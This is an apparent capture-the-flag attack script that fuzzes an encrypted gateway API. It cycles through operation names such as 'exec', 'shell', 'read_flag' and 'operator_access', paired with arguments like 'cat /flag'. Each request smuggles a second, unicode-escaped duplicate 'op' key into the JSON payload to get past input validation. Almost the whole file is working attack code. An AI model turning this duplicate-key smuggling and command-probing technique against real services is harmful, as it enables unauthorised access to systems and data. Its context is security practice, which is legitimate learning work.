#!/usr/bin/env python3
"""Single-key args sweep: test exact minimal arg dicts (strict handlers might reject mega-args)."""
import sys, json, os, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

OPS = ["read", "read_file", "read_box", "box", "box_read", "operator", "operator_access", "access",
       "exec", "shell", "cat", "get_file", "file", "flag", "read_flag", "get_flag", "archive",
       "logs", "config", "whoami", "list_files", "get_operator_access", "operator_read", "read_secret",
       "read_token", "debug", "backup", "status", "ping", "search"]

def call_raw(g, pt):
    g.seq += 1; seq = g.seq; iv = os.urandom(12)
    out = g.key.encrypt(iv, pt, g.aad(seq))
    env = {"sid": g.sid, "seq": seq, "iv": gw.b64e(iv), "ct": gw.b64e(out[:-16]), "tag": gw.b64e(out[-16:])}
    return g.gateway_raw(env)

def main():
    g = gw.Gateway(); g.boot()
    shapes = [
        ("path", "/flag"), ("file", "/flag"), ("filename", "/flag"), ("target", "/flag"),
        ("cmd", "cat /flag"), ("command", "cat /flag"), ("q", "flag"), ("query", "flag"),
        ("id", "flag"), ("name", "flag"), ("key", "flag"), ("value", "flag"),
        ("token", g.token), ("code", 126), ("node", "tele-a1"), ("host", "tele-a1"),
        ("channel", "oa"), ("role", "operator"), ("access", "oa"), ("operator", True),
    ]
    n = 0; hits = 0
    for op in OPS:
        for k, v in shapes:
            args = {k: v}
            pt = ('{"op":"status","\\u006fp":' + json.dumps(op) + ',"args":' + json.dumps(args) + '}').encode()
            try: st, _, body = call_raw(g, pt)
            except Exception as e:
                print("EXC", op, k, repr(e)[:40], flush=True); time.sleep(1.0); continue
            n += 1
            if not (st == 400 and b"bad envelope" in body):
                hits += 1; print("HIT", op, k, "=>", st, body[:250], flush=True)
            time.sleep(0.4)
        print("done op", op, "n", n, "hits", hits, flush=True)
    print("DONE", n, "hits", hits, flush=True)

if __name__ == '__main__': main()
